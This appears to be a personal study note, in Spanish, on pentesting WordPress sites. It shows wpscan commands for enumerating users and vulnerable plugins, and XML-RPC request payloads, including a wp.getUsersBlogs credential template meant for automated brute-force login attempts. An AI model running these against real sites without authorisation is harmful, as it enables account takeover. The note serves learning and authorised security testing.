Wordpress es un CMS muy popular, esto significa que si sabemos su versión, plugins etc, podemos desarrollar un plan y ver puntos debiles. Un CMS es un sistema de gestión de contenido que permite crear, gestionar y publicar contenido digital en la web sin necesidad de programar todo desde 0. 

**Componentes principales de un CMS:**

Editor de contenido: donde escribes artículos, publicas noticias, subes imágenes, etc.

Base de datos: guarda toda la información de tu sitio, como usuarios, publicaciones y configuraciones.

Plantillas o temas: determinan la apariencia visual del sitio sin tocar el código.

Plugins o extensiones: agregan funcionalidades extra, como formularios de contacto, SEO, seguridad, tiendas en línea, etc.

**Ejemplos de CMS:**

WordPress: el más popular, usado en blogs, páginas web y tiendas.

Joomla: más flexible para sitios complejos.

Drupal: potente y seguro, usado en sitios grandes y gubernamentales.

### Enumeración de Wordpress

Para enumerar wordpress y empezar a recopilar información, ocupamos wpscan. Nos permite identificar:

- **Versión de WordPress**
- **Usuarios registrados**
- **Plugins instalados y vulnerables**
- **Temas activos y vulnerables**

**comando**

`wpscan --url https://example.com`

Esto te da un **reconocimiento inicial**: versión del CMS, algunos plugins y temas activos.

**enumeración usuarios**

`wpscan --url https://example.com --enumerate u`

- Por ejemplo, si el sitio tiene un usuario “admin”, esto lo descubre.
- Con esto ya tienes un objetivo para pruebas de contraseñas débiles.


**Enumerar plugins vulnerables**

`wpscan --url https://example.com --enumerate vp` %% o -e vp%%

- Te muestra qué plugins tienen **vulnerabilidades conocidas**, lo cual es oro para un pentester.

**Enumerar ambos**

`wpscan --url https://example.com --enumerate vp,u `
o
`wpscan --url https://example.com -e vp,u `

### XMLRPC.php

Es un archivo crítico y siempre debemos de buscar si está expuesto.  Este archivo está en la raíz de un WordPress (`https://example.com/xmlrpc.php`) y acepta peticiones en formato **XML**.

- Permite que apps externas interactúen con WordPress usando **XML-RPC**.
- Funciones comunes: publicar entradas, actualizar contenido, consultar información. Básicamente lo podemos usar para enumerar usuarios validos y contraseñas.


**Por qué es un riesgo**

- Permite ataques de **fuerza bruta masivos** sin bloquearse, porque las solicitudes van por un endpoint diseñado para múltiples conexiones.
- Un atacante puede probar miles de combinaciones de usuario/contraseña en segundos.

**Cómo verificar**

![[Pasted image 20250905130550.png]]

Esto nos va a indicar que existe xmlrpc.php. 

Posteriormente podemos ver que metodos hay disponibles para ver que podemos enumerar.

https://github.com/rm-onata/xmlrpc-attack  %%xml template inyection%%

`POST /xmlrpc.php HTTP/1.1`
`Host: example.com`
`Content-Length: 135`

`<?xml version="1.0" encoding="utf-8"?>`
`<methodCall>`
`<methodName>system.listMethods</methodName>`
`<params></params>`
`</methodCall>`

Este template lo podemos usar para listar los metodos usando POST. Primero guardamos el payload en un archivo.xml y hacemos la petición por POST

usando el **comando** 

`curl -s -X POST http://localhost:31337 -d@archivo.xml`

![[Pasted image 20250905131252.png]]

Nos devuelve los metodos disponibles. 

Una vez teniendo los metodos nos vamos a centrar en el **get.UsersBlogs**

`<?xml version="1.0" encoding="utf-8"?>`
`<methodCall>`
  `<methodName>wp.getUsersBlogs</methodName>`
  `<params>`
    `<param>`
      `<value><string>admin</string></value>   <!-- Usuario -->`
    `</param>`
    `<param>`
      `<value><string>password123</string></value>  <!-- Contraseña -->`
    `</param>`
  `</params>`
`</methodCall>`

Utilizando ese payload xml, podríamos automatizar un ataque de fuerza bruta:

![[Pasted image 20250905132537.png]]

/home/eyn_rand/bin/scripts/xmlbrt